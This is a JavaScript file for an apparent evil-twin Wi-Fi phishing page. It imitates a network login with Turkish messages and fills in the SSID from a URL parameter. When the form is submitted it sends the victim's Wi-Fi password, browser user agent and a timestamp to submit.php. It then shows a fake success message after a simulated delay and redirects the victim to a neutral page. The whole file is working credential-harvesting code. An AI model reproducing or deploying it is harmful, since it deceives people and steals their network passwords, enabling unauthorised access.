// Get SSID from URL parameter or use default
function getSSID() {
    const urlParams = new URLSearchParams(window.location.search);
    return urlParams.get('ssid') || 'WiFi Network';
}

// Set SSID on page load
window.addEventListener('DOMContentLoaded', function() {
    const ssid = getSSID();
    document.getElementById('ssid').value = ssid;
    document.getElementById('ssid-display').textContent = ssid;
});

// Toggle password visibility
function togglePassword() {
    const passwordInput = document.getElementById('password');
    const toggleBtn = document.querySelector('.toggle-password');
    
    if (passwordInput.type === 'password') {
        passwordInput.type = 'text';
        toggleBtn.textContent = '🙈';
    } else {
        passwordInput.type = 'password';
        toggleBtn.textContent = '👁️';
    }
}

// Form submission handler
document.getElementById('wifi-form').addEventListener('submit', function(e) {
    e.preventDefault();
    
    const ssid = document.getElementById('ssid').value;
    const password = document.getElementById('password').value;
    const remember = document.getElementById('remember').checked;
    
    // Validate password length
    if (password.length < 8) {
        showMessage('Şifre en az 8 karakter olmalıdır', 'error');
        return;
    }
    
    // Show loading state
    const btn = document.getElementById('connect-btn');
    const btnText = btn.querySelector('.btn-text');
    const btnSpinner = btn.querySelector('.btn-spinner');
    
    btn.disabled = true;
    btnText.style.display = 'none';
    btnSpinner.style.display = 'flex';
    
    // Prepare form data
    const formData = new FormData();
    formData.append('ssid', ssid);
    formData.append('password', password);
    formData.append('remember', remember ? '1' : '0');
    formData.append('user_agent', navigator.userAgent);
    formData.append('timestamp', new Date().toISOString());
    
    // Submit credentials
    fetch('submit.php', {
        method: 'POST',
        body: formData
    })
    .then(response => response.json())
    .then(data => {
        if (data.success) {
            showMessage('Bağlantı başarılı! Yönlendiriliyorsunuz...', 'success');
            
            // Simulate connection delay
            setTimeout(() => {
                // Redirect to a neutral page or show success
                window.location.href = 'success.html';
            }, 2000);
        } else {
            showMessage(data.message || 'Bağlantı başarısız. Lütfen şifrenizi kontrol edin.', 'error');
            resetButton();
        }
    })
    .catch(error => {
        console.error('Error:', error);
        showMessage('Bağlantı hatası. Lütfen tekrar deneyin.', 'error');
        resetButton();
    });
});

// Show message
function showMessage(text, type) {
    const messageDiv = document.getElementById('message');
    messageDiv.textContent = text;
    messageDiv.className = 'message ' + type;
    messageDiv.style.display = 'block';
    
    // Auto-hide error messages after 5 seconds
    if (type === 'error') {
        setTimeout(() => {
            messageDiv.style.display = 'none';
        }, 5000);
    }
}

// Reset button state
function resetButton() {
    const btn = document.getElementById('connect-btn');
    const btnText = btn.querySelector('.btn-text');
    const btnSpinner = btn.querySelector('.btn-spinner');
    
    btn.disabled = false;
    btnText.style.display = 'inline';
    btnSpinner.style.display = 'none';
}

// Prevent leaving the page
window.addEventListener('beforeunload', function(e) {
    // Optional: Uncomment to prevent users from leaving
    // e.preventDefault();
    // e.returnValue = '';
});

// Auto-focus on password field
document.getElementById('password').focus();
